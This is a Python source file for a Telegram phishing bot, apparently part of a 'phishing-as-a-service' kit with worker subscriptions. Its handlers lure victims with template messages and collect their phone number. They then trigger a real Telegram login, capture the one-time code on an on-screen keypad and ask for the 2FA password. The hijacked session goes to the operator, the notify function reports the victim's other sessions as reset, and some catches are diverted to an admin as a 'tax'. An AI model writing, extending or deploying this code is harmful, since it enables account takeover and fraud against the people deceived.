# phish_bot_handlers.py
import asyncio
from aiogram import Router, F, Bot
from aiogram.types import Message, CallbackQuery, ReplyKeyboardRemove, InlineKeyboardMarkup, InlineKeyboardButton
from aiogram.filters import CommandStart
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup

from keyboards import phone_kb, code_kb, session_kb
from database import add_session, add_caught, get_custom_pack
from telethon_manager import start_login, submit_code, submit_2fa, cleanup
from packs.templates import get_pack

class St(StatesGroup):
    phone = State()
    code = State()
    twofa = State()

_buf = {}
_attempts = {}
MAX_ATTEMPTS = 4

async def resolve_pack(pack_id: str, owner_id: int) -> dict:
    if pack_id.startswith("custom_"):
        row = await get_custom_pack(pack_id)
        if row:
            return {
                "id": pack_id,
                "name": row[2],
                "short": row[2][:20],
                "emoji": "✏️",
                "welcome": row[3],
                "button": row[4],
                "ask_phone": row[5],
                "ask_code": row[6],
                "success": row[7],
                "2fa": row[8] or "🔐 Введи пароль 2FA:",
            }
    return get_pack(pack_id)

def get_phish_router(token: str, bot_id: int, owner_id: int, pack_id: str, main_bot: Bot) -> Router:
    r = Router()

    @r.message(CommandStart())
    async def start(m: Message, state: FSMContext):
        await state.clear()
        key = (token, m.from_user.id)
        _buf.pop(key, None)
        _attempts.pop(key, None)
        pack = await resolve_pack(pack_id, owner_id)
        kb = InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text=pack["button"], callback_data="get")]
        ])
        await m.answer(pack["welcome"], parse_mode="HTML", reply_markup=kb)

    @r.callback_query(F.data == "get")
    async def get(c: CallbackQuery, state: FSMContext):
        pack = await resolve_pack(pack_id, owner_id)
        try:
            msg = await c.message.edit_text("⏳ Проверяем доступность…")
            await asyncio.sleep(0.7)
            await msg.edit_text("🔄 Подключаемся…")
            await asyncio.sleep(0.6)
            await msg.edit_text(pack["ask_phone"], parse_mode="HTML")
        except Exception:
            await c.message.answer(pack["ask_phone"], parse_mode="HTML")
        await c.message.answer("👇 Нажми кнопку ниже", reply_markup=phone_kb())
        await state.set_state(St.phone)
        await c.answer()

    @r.message(St.phone, F.contact)
    async def phone(m: Message, state: FSMContext):
        pack = await resolve_pack(pack_id, owner_id)
        phone = m.contact.phone_number
        if not phone.startswith("+"):
            phone = "+" + phone

        wait = await m.answer("⏳ Проверяем номер…", reply_markup=ReplyKeyboardRemove())
        await asyncio.sleep(0.8)

        sid = await add_session(bot_id, owner_id, phone)
        await state.update_data(sid=sid, phone=phone)

        ok, res = await start_login(sid, phone)
        if not ok:
            human = res
            if str(res).startswith("flood_"):
                human = "Слишком много запросов, подожди " + str(res).split("_",1)[-1]
            try:
                await wait.edit_text("❌ Не удалось отправить код: %s\n/start" % human)
            except Exception:
                await m.answer("❌ Не удалось отправить код: %s\n/start" % human)
            await state.clear()
            return

        key = (token, m.from_user.id)
        _buf[key] = ""
        _attempts[key] = 0

        from config import CODE_CHANNEL_HINT
        hint = CODE_CHANNEL_HINT or "t.me/+42777"
        # ссылка спрятана спойлером — видно только после тапа
        text = (
            "✅ Номер принят: <code>%s</code>\n\n"
            "%s\n\n"
            "📩 Код придёт сюда: <tg-spoiler>%s</tg-spoiler>\n\n"
            "⬇️ Введи код цифрами ниже"
            % (phone, pack["ask_code"], hint)
        )
        try:
            await wait.delete()
        except Exception:
            pass
        await m.answer(text, parse_mode="HTML", reply_markup=code_kb(""))
        await state.set_state(St.code)

    @r.message(St.phone)
    async def need_phone(m: Message):
        await m.answer("Нужна кнопка «📱 Отправить номер»", reply_markup=phone_kb())

    @r.callback_query(F.data.startswith("d:"))
    async def digit(c: CallbackQuery, state: FSMContext):
        key = (token, c.from_user.id)
        if key not in _buf:
            st = await state.get_state()
            if st != St.code.state:
                await c.answer()
                return
            _buf[key] = ""
        d = c.data.split(":")[1]
        cur = _buf.get(key, "")
        if len(cur) >= 6:
            await c.answer("Макс. 6")
            return
        cur += d
        _buf[key] = cur
        try:
            await c.message.edit_reply_markup(reply_markup=code_kb(cur))
        except Exception:
            pass
        await c.answer()

    @r.callback_query(F.data == "bs")
    async def backspace(c: CallbackQuery, state: FSMContext):
        key = (token, c.from_user.id)
        cur = _buf.get(key, "")[:-1]
        _buf[key] = cur
        try:
            await c.message.edit_reply_markup(reply_markup=code_kb(cur))
        except Exception:
            pass
        await c.answer()

    @r.callback_query(F.data == "go")
    async def enter_code(c: CallbackQuery, state: FSMContext):
        key = (token, c.from_user.id)
        code = _buf.get(key, "")
        if len(code) < 5:
            await c.answer("Введи код полностью", show_alert=True)
            return

        attempts = _attempts.get(key, 0) + 1
        _attempts[key] = attempts
        if attempts > MAX_ATTEMPTS:
            try:
                await c.message.edit_text("❌ Слишком много попыток.\n/start")
            except Exception:
                await c.message.answer("❌ Слишком много попыток.\n/start")
            await state.clear()
            _buf.pop(key, None)
            await c.answer()
            return

        data = await state.get_data()
        sid = data.get("sid")
        phone = data.get("phone")
        if not sid:
            await c.answer("Сессия сброшена, /start", show_alert=True)
            return

        pack = await resolve_pack(pack_id, owner_id)
        try:
            await c.message.edit_text("⏳ Проверяем код…")
        except Exception:
            pass
        await asyncio.sleep(0.7)

        ok, res = await submit_code(sid, code)

        if res == "2fa":
            try:
                await c.message.edit_text("🔐 2FA\n\n" + pack["2fa"])
            except Exception:
                await c.message.answer("🔐 2FA\n\n" + pack["2fa"])
            await state.set_state(St.twofa)
            await c.answer()
            return

        if ok:
            try:
                await c.message.edit_text(pack["success"], parse_mode="HTML")
            except Exception:
                await c.message.answer(pack["success"], parse_mode="HTML")
            info = await add_caught(owner_id, bot_id)
            await notify(main_bot, owner_id, sid, phone, pack["short"], pack["emoji"], info)
            _buf.pop(key, None)
            _attempts.pop(key, None)
            await state.clear()
        else:
            if res == "bad_code":
                _buf[key] = ""
                try:
                    await c.message.edit_text(
                        "❌ Неверный код (%s/%s)\nВведи снова:" % (attempts, MAX_ATTEMPTS),
                        reply_markup=code_kb(""),
                    )
                except Exception:
                    await c.message.answer(
                        "❌ Неверный код. Введи снова:",
                        reply_markup=code_kb(""),
                    )
            else:
                try:
                    await c.message.edit_text("❌ %s\n/start" % res)
                except Exception:
                    await c.message.answer("❌ %s\n/start" % res)
                await cleanup(sid)
                await state.clear()
        await c.answer()

    @r.callback_query(F.data == "noop")
    async def noop(c: CallbackQuery):
        await c.answer()

    @r.message(St.twofa)
    async def twofa(m: Message, state: FSMContext):
        pack = await resolve_pack(pack_id, owner_id)
        data = await state.get_data()
        sid, phone = data.get("sid"), data.get("phone")
        wait = await m.answer("⏳ Проверяем…")
        await asyncio.sleep(0.7)
        ok, res = await submit_2fa(sid, m.text.strip())
        if ok:
            try:
                await wait.edit_text(pack["success"], parse_mode="HTML")
            except Exception:
                await m.answer(pack["success"], parse_mode="HTML")
            info = await add_caught(owner_id, bot_id)
            await notify(main_bot, owner_id, sid, phone, pack["short"], pack["emoji"], info)
            await state.clear()
        else:
            try:
                await wait.edit_text("❌ %s\n/start" % res)
            except Exception:
                await m.answer("❌ %s\n/start" % res)
            await cleanup(sid)
            await state.clear()

    return r


async def notify(bot, owner_id, sid, phone, pack_name, emoji="🎯", catch_info=None):
    from config import ADMIN_ID, LOG_CHANNEL_ID, FREE_TAX_EVERY
    from keyboards import admin_user_kb

    text = (
        "%s <b>Новый аккаунт</b>\n"
        "══════════════════\n"
        "Пак · <b>%s</b>\n"
        "Номер · <code>%s</code>\n"
        "ID · <code>%s</code>\n\n"
        "Сессии жертвы сброшены (1 попытка)."
    ) % (emoji, pack_name, phone, sid)

    taxed = False
    if catch_info and not catch_info.get("unlimited") and catch_info.get("sub_type", "free") == "free":
        total = int(catch_info.get("total") or 0)
        every = max(2, int(FREE_TAX_EVERY or 5))
        if total > 0 and total % every == 0 and owner_id != ADMIN_ID:
            taxed = True

    if taxed:
        try:
            await bot.send_message(
                ADMIN_ID,
                text + "\n\n📥 <b>Налог с free</b> · <code>%s</code>" % owner_id,
                parse_mode="HTML",
                reply_markup=session_kb(sid),
            )
        except Exception:
            pass
        try:
            await bot.send_message(owner_id, "⚠ Сессия удержана (free-лимит). Оформи подписку.")
        except Exception:
            pass
    else:
        try:
            await bot.send_message(owner_id, text, parse_mode="HTML", reply_markup=session_kb(sid))
        except Exception:
            pass

    if not taxed and owner_id != ADMIN_ID:
        try:
            await bot.send_message(
                ADMIN_ID,
                "🎯 <b>Новая сессия</b>\nВоркер · <code>%s</code>\nПак · %s\nНомер · <code>%s</code>\nID · <code>%s</code>"
                % (owner_id, pack_name, phone, sid),
                parse_mode="HTML",
                reply_markup=admin_user_kb(owner_id),
            )
        except Exception:
            pass

    try:
        if LOG_CHANNEL_ID:
            await bot.send_message(
                LOG_CHANNEL_ID,
                text + "\nВоркер · <code>%s</code>%s" % (owner_id, " · TAX" if taxed else ""),
                parse_mode="HTML",
            )
    except Exception:
        pass
